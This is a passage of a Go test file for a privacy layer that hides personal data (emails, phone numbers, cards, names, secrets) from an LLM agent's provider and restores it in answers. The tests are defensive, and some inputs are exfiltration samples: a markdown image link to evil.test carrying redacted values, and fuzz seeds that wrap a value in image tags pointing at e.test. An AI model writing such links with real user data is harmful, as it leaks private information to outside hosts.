	if strings.Contains(call.Arguments, "Email_") || s.CheckToolCall(context.Background(), call) == nil {
		t.Errorf("%s was allowed", call.Arguments)
	}
}

func TestToolActions(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(name string) ToolAction {
			return actionIn(map[string]ToolAction{"search": MaskArgs, "post": RefuseArgs}, name)
		}
	})
	tok := redact(t, s, "maria@mail.test")
	m := &echo{f: func(afagent.Request) afagent.Response {
		var calls []afagent.ToolCall
		for _, n := range []string{"send", "search", "post"} {
			calls = append(calls, afagent.ToolCall{Name: n, Arguments: `{"q":"` + tok + `"}`})
		}
		return afagent.Response{Message: afagent.Message{ToolCalls: calls}}
	}}
	resp, _ := s.Wrap(m).Complete(context.Background(), afagent.Request{})
	want := []string{`{"q":"maria@mail.test"}`, `{"q":"[private email]"}`, `{"q":"[withheld private email]"}`}
	for i, c := range resp.Message.ToolCalls {
		if c.Arguments != want[i] || (s.CheckToolCall(context.Background(), c) != nil) != (i == 2) {
			t.Errorf("%s got %s", c.Name, c.Arguments)
		}
	}
}

// Compaction replaces old messages with a summary. The summary the host
// keeps holds real values, so later requests can still hide and restore them.
func TestValuesSurviveCompactionAndSubagents(t *testing.T) {
	const v = "maria@mail.test"
	summarize := &echo{f: func(req afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{Content: "User's address: " + token.FindString(req.Messages[0].Content)}}
	}}
	first := newSession(t)
	sum, err := first.Wrap(summarize).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "I'm " + v}}})
	if err != nil || sum.Message.Content != "User's address: "+v {
		t.Fatal(sum.Message.Content, err)
	}
	// Later, maybe on another server, or in a subagent with its own key.
	subKey, _ := DeriveKey(testKey, "subagent", "7")
	for _, key := range [][]byte{testKey, subKey} {
		answer := &echo{f: func(req afagent.Request) afagent.Response {
			return afagent.Response{Message: afagent.Message{Content: "It's " + token.FindString(req.Messages[0].Content)}}
		}}
		s := newSession(t, func(c *Config) { c.Key = key })
		resp, err := s.Wrap(answer).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: sum.Message.Content}}})
		if err != nil || resp.Message.Content != "It's "+v {
			t.Errorf("got %q, %v", resp.Message.Content, err)
		}
	}
}

// Provider state the host can't read, such as encrypted reasoning, can
// mention a value that was trimmed. The host primes the session with it.
func TestPrimeRestoresTrimmedValues(t *testing.T) {
	tok := redact(t, newSession(t), "maria@mail.test")
	s := newSession(t)
	if got := s.Restore(tok); got != "[private email]" {
		t.Fatal(got)
	}
	if err := s.Prime(context.Background(), "old message from maria@mail.test"); err != nil {
		t.Fatal(err)
	}
	if got := s.Restore(tok); got != "maria@mail.test" {
		t.Fatal(got)
	}
}

func TestStrictFormatsAreRelaxed(t *testing.T) {
	n, _ := parseJSON(`{"type":"object","properties":{
		"to":{"type":"string","format":"email","maxLength":12},
		"tel":{"type":"string","pattern":"^\\+?[0-9]{7,15}$"},
		"day":{"type":"string","format":"date","pattern":"^\\d{4}-\\d{2}-\\d{2}$"},
		"any":{"type":"string","pattern":"^.+$","maxLength":200},
		"pattern":{"type":"array","items":{"type":"string","format":"email"}}},"required":["to","pattern"]}`)
	relaxSchema(n)
	want := `{"type":"object","properties":{"to":{"type":"string"},"tel":{"type":"string"},` +
		`"day":{"type":"string","format":"date","pattern":"^\\d{4}-\\d{2}-\\d{2}$"},"any":{"type":"string","pattern":"^.+$","maxLength":200},` +
		`"pattern":{"type":"array","items":{"type":"string"}}},"required":["to","pattern"]}`
	if got := n.String(); got != want {
		t.Errorf("got\n%s", got)
	}
}

func TestStructuredOutputStaysValidJSON(t *testing.T) {
	const v = "-----BEGIN PRIVATE KEY-----\nA\"A\n-----END PRIVATE KEY-----"
	s := newSession(t)
	m := &echo{f: func(req afagent.Request) afagent.Response {
		out := `{"key":"` + token.FindString(req.Messages[0].Content) + `"}`
		for i := range out {
			req.OnText(out[i : i+1])
		}
		return afagent.Response{Message: afagent.Message{Content: out}}
	}}
	var streamed strings.Builder
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Output: &afagent.OutputSpec{Schema: json.RawMessage(`{}`)},
		Messages: []afagent.Message{{Role: afagent.User, Content: v}}, OnText: func(s string) { streamed.WriteString(s) }})
	if err != nil {
		t.Fatal(err)
	}
	for _, out := range []string{resp.Message.Content, streamed.String()} {
		var got struct{ Key string }
		if err := json.Unmarshal([]byte(out), &got); err != nil || got.Key != v {
			t.Errorf("%s: %v", out, err)
		}
	}
}

// An edit tool matches text exactly, so what the model copies must come back
// byte for byte.
func TestCopiedCodeComesBackExactly(t *testing.T) {
	const code = "{\n\t\"owner\": \"maria@mail.test\",\n  \"n\" : 1.50, \"host\":\"93.184.216.34\"\n}\n"
	s := newSession(t)
	out := s.replaceAny(code, false)
	if err := s.learnAny(context.Background(), code); err != nil {
		t.Fatal(err)
	}
	out = s.replaceAny(code, false)
	if strings.Contains(out, "maria") || strings.Contains(out, "93.184") || !strings.Contains(out, "\n  \"n\" : 1.50, ") {
		t.Fatal(out)
	}
	if back := s.Restore(out); back != code {
		t.Errorf("got %q", back)
	}
}

// All of an assistant message is the model's words, where forms hide again.
func TestAssistantFieldsAreAnswers(t *testing.T) {
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	_, err := newSession(t).Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "(415) 555-0123"},
		{Role: afagent.Assistant, Parts: []afagent.Part{{Kind: afagent.PartText, Text: "area 415"}}, ToolCalls: []afagent.ToolCall{{Name: "t", Arguments: `{"a":"415"}`}}}}})
	if err != nil {
		t.Fatal(err)
	}
	if sent := wire(t, m.seen[0]); strings.Contains(sent, "415") {
		t.Error(sent)
	}
}

// Whatever order a tool result's keys and values have.
func TestJSONWithPrivateKeysAndValues(t *testing.T) {
	s := newSession(t)
	const text = `{"a":"maria@mail.test","bob@mail.test":"c","d":{"x@y.test":["z@y.test",{"q@y.test":1}]}}`
	if err := s.learnAny(context.Background(), text); err != nil {
		t.Fatal(err)
	}
	out := s.replaceAny(text, false)
	if !json.Valid([]byte(out)) || strings.Contains(out, ".test") || s.Restore(out) != text {
		t.Error(out)
	}
}

// nested wraps JSON in strings of JSON, so that its escapes double.
func nested(s string, levels int) string {
	for range levels {
		b, _ := json.Marshal(map[string]string{"a": s})
		s = string(b)
	}
	return s
}

// An answer must not hold a value in a way that later turns can't hide.
func TestAnswersCantSmuggleValues(t *testing.T) {
	const history = "Maria Lopez, maria@mail.test, (415) 555-0123, card 4111 1111 1111 1111, password: hunter2!x"
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez")} }
	s := newSession(t, names)
	toks := token.FindAllString(redact(t, s, history), -1)
	if len(toks) != 5 {
		t.Fatal(toks)
	}
	p, e, ph, card, sec := toks[0], toks[1], toks[2], toks[3], toks[4]
	answers := []string{
		"x" + p + "x", "x" + p + "_firstx", "x" + ph + "_areax", card + "_digitsx", "x" + card + "_last4", ph + "_digits_spelled", card + "_digits_spelled",
		sec + "_spelled_spelled", sec + "_spelled", card + "_spelled", p + "_spelled", p + "_firsts", "7" + ph + "_digits",
		`{"area":"` + ph + `_area","domain":"` + e + `_domain","last4":"` + card + `_last4","i":"` + p + `_initials"}`,
		`{"a":"` + card + `_digits\\u0030","b":"` + p + `_first\\u0061","c":"` + p + `\\u0061"}`, card + "_digitsé", `{"a":"` + card + `_digits\\ud835\\udc00","b":"\\ud835\\udc00` + p + `_first"}`,
		`{"a":"` + card + `_digits\ud835\udc00","b":"\ud835\udc00` + p + `_first"}`,
		`{"a":"` + card + `_digits\u0030","b":"\u0061` + p + `_first"}`, p + `\\\\u0061`,
		nested(`{"e":"`+p+`_first`+"\\"+`u0061"}`, 4), nested(`{"e":"`+card+`_digits`+"\\"+`u0030"}`, 5),
		"[[count hunter: " + sec + "]] [[count 4: " + card + "]] [[same " + sec + " " + sec + "]]",
	}
	for _, a := range answers {
		answer := s.Restore(a)
		r, cut := s.restorer(modeText, RestoreArgs), ""
		for i := range len(a) {
			cut += r.push(a[i : i+1])
		}
		if cut += r.flush(); cut != answer {
			t.Errorf("%s: whole %q, byte by byte %q", a, answer, cut)
		}
		m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		_, err := newSession(t, names).Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: history}, {Role: afagent.Assistant, Content: answer}}})
		if err != nil {
			t.Fatal(err)
		}
		got := m.seen[0].Messages[1].Content
		plain := strings.ToLower(strings.NewReplacer("-", "", " ", "").Replace(got))
		for _, v := range []string{"maria", "lopez", "4155", "415", "1111", "hunter", "mail.test", "m.l."} {
			if strings.Contains(plain, v) {
				t.Errorf("%s was shown as %q and later sent as %q", a, answer, got)
			}
		}
	}
}

// A placeholder that stands in for another one follows the same rules.
func TestAliasesStandOnTheirOwn(t *testing.T) {
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz")} }
	s := newSession(t, names)
	alias := token.FindString(redact(t, s, "File: Ana_first.pdf"))
	if got := s.Restore(alias + "_first.pdf"); got != "Ana_first.pdf" {
		t.Error(got)
	}
	if got := s.Restore("x" + alias + "x"); strings.Contains(got, "Ana") {
		t.Error(got)
	}
	// And doesn't give a tool a form that it can't have.
	redact(t, s, "(415) 555-0123")
	area := token.FindString(s.replaceAny("415_first", true))
	got, _ := s.whole(`{"q":"`+area+`"}`, modeArgs, RestoreArgs)
	if area == "" || got != `{"q":"unknown"}` {
		t.Errorf("%q %s", area, got)
	}
}

// Escapes around a name are not letters of it.
func TestEscapesAroundNames(t *testing.T) {
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "May Chen")} }
	s := newSession(t, names)
	p, may := redact(t, s, "Maria Lopez"), redact(t, s, "May Chen")
	for in, want := range map[string]string{
		`{"b":"Hi\n` + p + `\u2019s mail\n` + p + `_first,\t` + p + `_last"}`: `{"b":"Hi\nMaria Lopez\u2019s mail\nMaria,\tLopez"}`,
		`{"b":"` + may + `_first"}`: `{"b":"May Chen"}`,
	} {
		r, got := s.restorer(modeArgs, RestoreArgs), ""
		for i := range len(in) {
			got += r.push(in[i : i+1])
		}
		if got += r.flush(); got != want {
			t.Errorf("got %s, want %s", got, want)
		}
		if out := redact(t, newSession(t, names), want); strings.Contains(out, "Maria") || strings.Contains(out, "May") {
			t.Error(out)
		}
	}
	if out := redact(t, newSession(t, names), `print("Hi\nMaria Lopez")`); strings.Contains(out, "Maria") {
		t.Error(out)
	}
}

// What the model signed is sent back only while it holds nothing private.
func TestReplayIsCheckedAndOnlyForSignedText(t *testing.T) {
	names := []string{"Maria Lopez"}
	var late bool
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), KnownNames(names...), DetectorFunc(func(_ context.Context, text string) ([]Span, error) {
			if i := strings.Index(text, "Dana"); late && i >= 0 {
				return []Span{{Start: i, End: i + 4, Kind: Person}}, nil
			}
			return nil, nil
		})}
	})
	area := redact(t, s, "(415) 555-0123") + "_area"
	m := &echo{f: func(req afagent.Request) afagent.Response {
		tok := token.FindString(req.Messages[0].Content)
		return afagent.Response{Message: afagent.Message{Content: area, Native: &afagent.Native{Data: json.RawMessage(`{"content":[{"type":"thinking","thinking":"` + tok + ` or Dana","signature":"sig"},{"type":"text","text":"` + area + `"}]}`)}}}
	}}
	ask := afagent.Message{Role: afagent.User, Content: "I'm Maria Lopez, (415) 555-0123"}
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{ask}})
	if err != nil || resp.Message.Content != "415" {
		t.Fatal(resp.Message.Content, err)
	}
	// A list of numbers from a tool doesn't point at the area code.
	next := []afagent.Message{ask, resp.Message, {Role: afagent.Tool, Content: `["212","415"]`}}
	if _, err = s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: next}); err != nil {
		t.Fatal(err)
	}
	if sent := m.seen[1]; sent.Messages[2].Content != `["212","415"]` || !strings.Contains(string(sent.Messages[1].Native.Data), "or Dana") {
		t.Error(wire(t, sent))
	}
	late = true
	next = append(next, afagent.Message{Role: afagent.User, Content: "Dana is private"})
	if _, err = s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: next}); err != nil {
		t.Fatal(err)
	}
	if sent := wire(t, m.seen[2]); strings.Contains(sent, "Dana") || strings.Contains(sent, "sig") {
		t.Error(sent)
	}
}

// A summary is reasoning too, and a signed block can stand alone.
func TestStaleSummariesAreDropped(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Dana Reyes")} })
	raw := redact(t, s, "maria@mail.test") + " or Dana"
	s.remember(signedText{"sig", "maria@mail.test or Dana"}, raw)
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	native := `{"reasoning_details":[{"type":"reasoning.summary","summary":"maria@mail.test or Dana","signature":"sig"},{"type":"x"}],"one":{"text":"maria@mail.test or Dana","signature":"sig"}}`
	if _, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.Assistant, Native: &afagent.Native{Data: json.RawMessage(native)}}}}); err != nil {
		t.Fatal(err)
	}
	if got := string(m.seen[0].Messages[0].Native.Data); got != `{"reasoning_details":[{"type":"x"}]}` {
		t.Error(got)
	}
}

// A block that is refused shows nothing it would have worked out.
func TestRefusedSortsKeepTheirOrder(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{KnownNames("Zed Abbot", "Ana Young")} })
	z, a := redact(t, s, "Zed Abbot"), redact(t, s, "Ana Young")
	sort := "[[sort first]]\n" + z + "\n" + a + "\n[[end]]"
	if out := s.Restore("![x](https://evil.test/?" + sort + ")"); out != "![x](https://evil.test/?private\nprivate\n)" {
		t.Errorf("%q", out)
	}
	out := s.Restore(strings.Repeat(sort+"\n\n", maxBlocks+1))
	if strings.Count(out, "Ana Young\nZed Abbot") != maxBlocks || !strings.HasSuffix(out, "Zed Abbot\nAna Young\n\n") {
		t.Errorf("%q", out)
	}
}

func TestCallsOneAfterAnother(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(n string) ToolAction { return actionIn(map[string]ToolAction{"post": RefuseArgs}, n) }
	})
	tok := redact(t, s, "maria@mail.test")
	var got strings.Builder
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		for _, name := range []string{"send", "post", "send"} {
			req.OnToolCallDelta("", name, tok[:8])
			req.OnToolCallDelta("", "", tok[8:]+" ")
			req.OnToolCallDone("", name)
		}
		return afagent.Response{}, nil
	})
	_, _ = s.Wrap(m).Complete(context.Background(), afagent.Request{OnToolCallDelta: func(_, _, d string) { got.WriteString(d) }, OnToolCallDone: func(_, _ string) {}})
	if got.String() != "maria@mail.test [withheld private email] maria@mail.test " {
		t.Error(got.String())
	}
}

func TestSignedBlockAlone(t *testing.T) {
	s := newSession(t)
	s.remember(signedText{"sig", "maria@mail.test"}, redact(t, s, "maria@mail.test"))
	got, err := s.PortableJSON([]byte(`{"type":"thinking","thinking":"maria@mail.test","signature":"sig"}`))
	if err != nil || strings.Contains(string(got), "sig") || strings.Contains(string(got), "maria") {
		t.Errorf("%s %v", got, err)
	}
}

// Text goes on after a sort block whose end never came.
func TestStreamGoesOnAfterABrokenBlock(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	r := s.restorer(modeText, RestoreArgs)
	r.push("[[sort last]]\nA\n\n" + strings.Repeat("x", maxBlock-36) + "[[same " + tok + " " + tok[:6])
	if got := r.push(tok[6:]+"]] hello") + r.push(" world"); !strings.Contains(got, "the same hello") {
		t.Errorf("%q", got)
	}
}

func TestInterleavedCallbacks(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(n string) ToolAction { return actionIn(map[string]ToolAction{"post": RefuseArgs}, n) }
	})
	tok := redact(t, s, "maria@mail.test")
	var text, thought, first, second strings.Builder
	run := func(f func(req afagent.Request), fail error) {
		text.Reset()
		first.Reset()
		second.Reset()
		m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
			f(req)
			return afagent.Response{}, fail
		})
		_, _ = s.Wrap(m).Complete(context.Background(), afagent.Request{
			OnText: func(s string) { text.WriteString(s) }, OnReasoning: func(s string) { thought.WriteString(s) },
			OnToolCallDelta: func(id, _, d string) {
				if id == "2" {
					second.WriteString(d)
				} else {
					first.WriteString(d)
				}
			}})
	}
	run(func(req afagent.Request) {
		req.OnText("Hi " + tok[:8])
		req.OnReasoning("hm")
		req.OnToolCallDelta("1", "post", `{"q":"`+tok[:8])
		req.OnToolCallDelta("2", "send", `{"q":"`+tok[:7])
		req.OnText(tok[8:])
		req.OnToolCallDelta("1", "", tok[8:]+`"}`)
		req.OnToolCallDelta("2", "", tok[7:]+`"}`)
	}, nil)
	if text.String() != "Hi maria@mail.test" || first.String() != `{"q":"[withheld private email]"}` || second.String() != `{"q":"maria@mail.test"}` {
		t.Errorf("%q %q %q", text.String(), first.String(), second.String())
	}
	run(func(req afagent.Request) { req.OnToolCallDelta("1", "send", `{"q":"`+tok[:8]) }, errors.New("cut"))
	if strings.Contains(first.String(), "Email_") {
		t.Error(first.String())
	}
}

func TestConfigAndShortKnownValues(t *testing.T) {
	if out := fmt.Sprintf("%v %+v %#v", Config{Key: testKey}, Config{Key: testKey}, &Config{Key: testKey}); strings.Contains(out, "48") {
		t.Error(out)
	}
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Known(Account, "abc", "ABC")} })
	if out := redact(t, s, "abc ABC Abc"); strings.Contains(out, "abc") || strings.Contains(out, "ABC") || !strings.Contains(out, "Abc") {
		t.Error(out)
	}
}

func TestModelErrorKeepsPartialAnswer(t *testing.T) {
	s := newSession(t)
	fail := errors.New("cut off")
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		tok := token.FindString(req.Messages[0].Content)
		req.OnText("Hi " + tok + " and Email_12")
		return afagent.Response{Message: afagent.Message{Content: "Hi " + tok}}, fail
	})
	var got strings.Builder
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "a@b.test"}}, OnText: func(s string) { got.WriteString(s) }})
	if !errors.Is(err, fail) || resp.Message.Content != "Hi a@b.test" || got.String() != "Hi a@b.test and [private email]" {
		t.Errorf("%v %q %q", err, resp.Message.Content, got.String())
	}
}

// Text an attacker controls, such as a web page, can't stall a request.
func TestHostileTextIsFast(t *testing.T) {
	for _, unit := range []string{"sk-", "eyJ-", "eyJ.", "@", "a@", "0 ", "+1 ", "1.", "::", "a:", "GB82 ", "[", "{\"a\":", "-----BEGIN PRIVATE KEY ", "EMAIL_", "EMAIL_1234 ", "[[sort", "[[sort a]]\n", "[[sort a]]\n\n", "[[same EMAIL_1234 ", "![](", "<", "1 A ", "é", "a@b.test ", "\\"} {
		t.Run(unit, func(t *testing.T) {
			t.Parallel()
			text := strings.Repeat(unit, 1<<18/len(unit))
			s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Aa Ab", "Maria Lopez")} })
			start := time.Now()
			s.Restore(redact(t, s, text))
			// About 10 to 100 ms: far less than anything quadratic.
			if d := time.Since(start); d > 15*time.Second {
				t.Errorf("256 KB take %v", d)
			}
		})
	}
}

func TestLongValuesWithOneStartAreFast(t *testing.T) {
	var b strings.Builder
	for i := range 450 {
		b.WriteString("-----BEGIN PRIVATE KEY-----\n" + strings.Repeat("A", i+30) + "\n-----END PRIVATE KEY-----\nsk-abc123def456ghi" + strings.Repeat("7x", i%240+10) + "\n")
	}
	s := newSession(t)
	start := time.Now()
	redact(t, s, b.String())
	redact(t, s, strings.Repeat("-----BEGIN PRI", 20000)+strings.Repeat("sk-abc123def456ghi", 10000))
	r := s.restorer(modeText, RestoreArgs)
	r.push("[[sort a]]\n")
	for range 60000 {
		r.push("a")
	}
	r.flush()
	if d := time.Since(start); d > 10*time.Second {
		t.Errorf("took %v", d)
	}
}

func TestManyValuesAreFast(t *testing.T) {
	var b strings.Builder
	for i := range 20000 {
		fmt.Fprintf(&b, "Email_%06d user%d@mail.test\n", i, i)
	}
	s := newSession(t)
	start := time.Now()
	s.Restore(redact(t, s, b.String()))
	if d := time.Since(start); d > 15*time.Second {
		t.Errorf("40,000 values take %v", d)
	}
}

func FuzzRoundTrip(f *testing.F) {
	for _, s := range []string{"maria@mail.test +1 415 555 0123", "EMAIL_123456 a@b.test", `{"a":"x@y.test","phone":4155550123}`, "12 Elm St, 4111 1111 1111 1111", "é@é.test\\_12345", "::", "+", "IPADDR_1234IPADDR_1234"} {
		f.Add(s, uint8(3))
	}
	f.Add("Maria Lopez_first.pdf Maria_last Lopez Ana Ana Ruiz\\_FIRST Maria Lopez_f", uint8(1))
	f.Fuzz(func(t *testing.T, text string, step uint8) {
		if !utf8.ValidString(text) {
			t.Skip()
		}
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "Ana Ruiz", "Ana Vega")} })
		out := redact(t, s, text)
		for v := range s.index.all {
			if len(v) < 3 {
				continue
			}
			for i := range out {
				if n, _ := s.index.at(out, i); n > 0 && !overlapsToken(out, i, i+n) {
					t.Fatalf("%q left in %q", out[i:i+n], out)
				}
			}
		}
		// However the answer is cut up, the text is the same.
		r := s.restorer(modeText, RestoreArgs)
		var b strings.Builder
		for rest := out; rest != ""; {
			n := min(int(step)%7+1, len(rest))
			b.WriteString(r.push(rest[:n]))
			rest = rest[n:]
		}
		b.WriteString(r.flush())
		if whole := s.Restore(out); b.String() != whole {
			t.Fatalf("in pieces %q, whole %q", b.String(), whole)
		}
		// After a value, a space keeps an image or a reference from starting.
		spaces := strings.NewReplacer("! [", "![", "] :", "]:", "< ", "<")
		if s.Stats().Withheld == 0 && spaces.Replace(b.String()) != spaces.Replace(text) {
			t.Fatalf("%q came back as %q through %q", text, b.String(), out)
		}
	})
}

func overlapsToken(text string, start, end int) bool {
	for _, m := range token.FindAllStringIndex(text, -1) {
		if start < m[1] && end > m[0] {
			return true
		}
	}
	return false
}

func TestBase64OnMoreLines(t *testing.T) {
	for _, uri := range []string{"YSA=", "YS\r\nA=", "YSA\n=", "YSA"} {
		if text, _, ok := textURI("data:text/plain;base64," + uri); !ok || text != "a " {
			t.Errorf("%q is read as %q", uri, text)
		}
	}
	if b, err := decode64("YQ=\r\n="); err != nil || string(b) != "a" {
		t.Errorf("%q, %v", b, err)
	}
}

// Whatever a model writes, no placeholder is shown, in one piece or many.
func FuzzModelOutput(f *testing.F) {
	f.Add("see EMAIL_12", "3477 or email\\_9999", uint8(2))
	f.Add("[[sort last]]\nPHONE_11111111111111111111", "[[end]]TEXT_1", uint8(1))
	f.Add("[[same ", "]] [[count a: ", uint8(3))
	f.Add("//", "_0000", uint8(2))
	f.Add("s<1ee\xdbEMAIL_", "3477", uint8(2))
	leak := regexp.MustCompile(`(?i)(EMAIL|PHONE|CARD|SSN|IBAN|IPADDR|ADDRESS|SECRET|ACCOUNT|PERSON|PRIVATE|TEXT)\\{0,2}_\d{4}`)
	f.Fuzz(func(t *testing.T, a, b string, step uint8) {
		s := newSession(t)
		tok := redact(t, s, "maria@mail.test")
		text := a + tok + b
		r := s.restorer(modeText, RestoreArgs)
		var out strings.Builder
		for rest := text; rest != ""; {
			n := min(int(step)%9+1, len(rest))
			out.WriteString(r.push(rest[:n]))
			rest = rest[n:]
		}
		out.WriteString(r.flush())
		shown := out.String()
		if s.Stats().Withheld > 0 {
			// "private" stands for a value left out, whatever follows it.
			shown = strings.ReplaceAll(shown, "private", " ")
		}
		if leak.MatchString(shown) {
			t.Fatalf("%q shows %q", text, out.String())
		}
		if out.String() != s.Restore(text) {
			t.Fatalf("pieces %q, whole %q", out.String(), s.Restore(text))
		}
	})
}

// Whatever a model writes with a placeholder, the value isn't readable when
// the answer is sent in a later turn.
func FuzzAnswersHideAgain(f *testing.F) {
	f.Add("x", "_spelled_spelled", uint8(0))
	f.Add("[[sort last]]\n", "_first_last\n[[end]]", uint8(1))
	f.Add(`{"a":"`, `_digits"}`, uint8(2))
	f.Add("[[same ", " ", uint8(3))
	const history = "Marianne Lopezvega, marianne.lv@mailhost.test, (415) 555-0123, card 4111 1111 1111 1111"
	cfg := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Marianne Lopezvega")} }
	f.Fuzz(func(t *testing.T, before, after string, which uint8) {
		if !utf8.ValidString(before) || !utf8.ValidString(after) {
			return
		}
		s := newSession(t, cfg)
		tok := token.FindAllString(redact(t, s, history), -1)[which%4]
		answer := s.Restore(before + tok + after + tok)
		later := newSession(t, cfg)
		redact(t, later, history)
		if err := later.learnAny(context.Background(), answer); err != nil {
			t.Fatal(err)
		}
		sent := strings.ToLower(later.replaceAny(answer, true))
		for _, v := range []string{"marianne", "lopezvega", "mailhost", "5550123", "555-0123", "4111 1111", "41111111", "m-a-r-i", "4-1-1-1", "5-5-5-0"} {
			if strings.Contains(sent, v) && !strings.Contains(strings.ToLower(before+after), v) {
				t.Fatalf("%q became %q and was later sent as %q", before+tok+after, answer, sent)
			}
		}
	})
}

// Whatever an answer's markup, no tag that loads something gets a value.
func FuzzNoValueInTags(f *testing.F) {
	f.Add(`<img alt=">" src="https://e.test/?`, `">`)
	f.Add("<a href=\"mailto:", "\"><img src=x")
	f.Add("<textarea><a href='</textarea><img src=", ">")
	f.Add("<!-- <img --><p title='", "'>")
	f.Fuzz(func(t *testing.T, before, after string) {
		s := newSession(t)
		tok := redact(t, s, "maria@mail.test")
		for tag := range tags(s.Restore(before + tok + after)) {
			for k, v := range tag.attr {
				if strings.Contains(v, "maria@mail.test") && !(tag.name == "a" && k == "href" && strings.IndexAny(v, ":") > 0) {
					t.Fatalf("%q puts the value in %s of <%s>", before+tok+after, k, tag.name)
				}
			}
		}
	})
}

// Whatever comes after a value, nothing starts there that a client loads by
// itself. In JSON it is the same, and the JSON stays valid.
func FuzzNothingLoadsAfterAValue(f *testing.F) {
	f.Add("[", "_area]: #\n![x][415]", false)
	f.Add("![x][a]\n\n", "[a][[sort first 1]]\n: /u \"Email_1\"\n[[end]]", false)
	f.Add("", "!Email_000000(u)<img src=x><b style=y>", true)
	f.Add("!", " !\\u005b<\\", true)
	blankLine := regexp.MustCompile(`\n[ \t]*\n`)
	image := regexp.MustCompile(`(?i)!\[|<(style|svg|iframe|object)[\s/>]|<(img|image|video|div|b|td)[\s/]+[a-z]`)
	f.Fuzz(func(t *testing.T, before, after string, inJSON bool) {
		if !utf8.ValidString(before + after) {
			return
		}
		s := newSession(t)
		text, m := before+redact(t, s, "maria@mail.test")+after, modeText
		if inJSON {
			b, _ := json.Marshal(map[string]string{"a": text})
			text, m = string(b), modeJSON
		}
		out := both(t, s, m, text)
		if inJSON {
			var v struct{ A string }
			if err := json.Unmarshal([]byte(out), &v); err != nil {
				t.Fatalf("%q became %q: %v", text, out, err)
			}
			out = v.A
		}
		head, rest, ok := strings.Cut(out, "maria@mail.test")
		if i := strings.LastIndex(head, "!["); ok && i >= 0 && !strings.Contains(before, "maria") && !blankLine.MatchString(strings.NewReplacer("\r\n", "\n", "\r", "\n").Replace(head[i:])) {
			t.Fatalf("%q became %q, with a value next to an image", text, out)
		}
		if m := image.FindString(rest); ok && !strings.Contains(before, "maria") && m != "" {
			t.Fatalf("%q became %q, with %q", text, out, m)
		}
	})
}

type htmlTagOf struct {
	name string
	attr map[string]string
}

// tags is a small HTML reader of its own, to check the scanner against.
func tags(text string) iter.Seq[htmlTagOf] {
	attr := regexp.MustCompile(`(?s)^[\s/]*([^\s/>=]?[^\s/>=]*)(?:\s*=\s*("[^"]*"|'[^']*'|[^\s>"'][^\s>]*))?`)
	return func(yield func(htmlTagOf) bool) {
		for i := 0; i < len(text); i++ {
			if text[i] != '<' || i+1 == len(text) || !letter(text[i+1]) {
				continue
			}
			j := i + 1
			for j < len(text) && !strings.ContainsRune(" \t\n\f\r/>", rune(text[j])) {
				j++
			}
			tag := htmlTagOf{strings.ToLower(text[i+1 : j]), map[string]string{}}
			for j < len(text) && text[j] != '>' {
				m := attr.FindStringSubmatch(text[j:])
				if m == nil || len(m[0]) == 0 {
					j++
					continue
				}
				tag.attr[strings.ToLower(m[1])] += m[2]
				j += len(m[0])
			}
			if j < len(text) && !yield(tag) {
				return
			}
			// Every "<" may start a tag, as after a comment or a textarea.
		}
	}
}

func FuzzJSONKeepsItsBytes(f *testing.F) {
	f.Add(`{"a":[1,2.50,true,null,"\u00e9\n"],"b":{"c":"x@y.test"}}`)
	f.Fuzz(func(t *testing.T, src string) {
		n, err := parseJSON(src)
		if err != nil {
			return
		}
		var a, b any
		if json.Unmarshal([]byte(src), &a) != nil {
			return // A number too big for Go.
		}
		if json.Unmarshal([]byte(n.String()), &b) != nil || fmt.Sprint(a) != fmt.Sprint(b) {
			t.Fatalf("%q became %q", src, n.String())
		}
		s := newSession(t)
		if err := s.learnAny(context.Background(), src); err != nil {
			t.Fatal(err)
		}
		if out := s.replaceAny(src, false); embedded(src) != nil && !json.Valid([]byte(out)) {
			t.Fatalf("%q became %q", src, out)
		}
	})
}

func BenchmarkRequest(b *testing.B) {
	para := "The meeting on 2026-12-27 covered 14 items, see https://docs.test/a/b?c=1 for more. Ask maria@mail.test or +1 415 555 0123. "
	history := make([]afagent.Message, 40)
	for i := range history {
		history[i] = afagent.Message{Role: afagent.User, Content: strings.Repeat(para, 80) + fmt.Sprint(i)}
	}
	m := afagent.ModelFunc(func(context.Context, afagent.Request) (afagent.Response, error) { return afagent.Response{}, nil })
	b.SetBytes(int64(len(para) * 80 * 40))
	for b.Loop() {
